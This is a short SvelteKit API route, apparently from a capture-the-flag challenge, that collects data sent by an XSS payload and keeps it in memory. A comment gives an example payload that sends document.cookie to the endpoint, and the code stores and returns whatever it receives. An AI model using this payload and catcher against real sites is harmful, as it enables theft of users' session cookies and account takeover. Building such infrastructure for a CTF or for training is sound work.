// src/routes/api/log/+server.js
// The XSS payload should exfiltrate here, e.g.:
//   fetch('/api/log?c=' + document.cookie)
// In-memory only — fine for a small/easy CTF; resets on cold start.
// For anything longer-running, swap this for Vercel KV / Upstash / a DB.
import { json } from '@sveltejs/kit';

let captured = [];

export async function GET({ url }) {
  const c = url.searchParams.get('c');
  const read = url.searchParams.get('read');

  if (c) {
    captured.push({ data: c, at: Date.now() });
    return json({ ok: true });
  }

  if (read === '1') {
    return json({ captured });
  }

  return json({ error: 'bad request' }, { status: 400 });
}
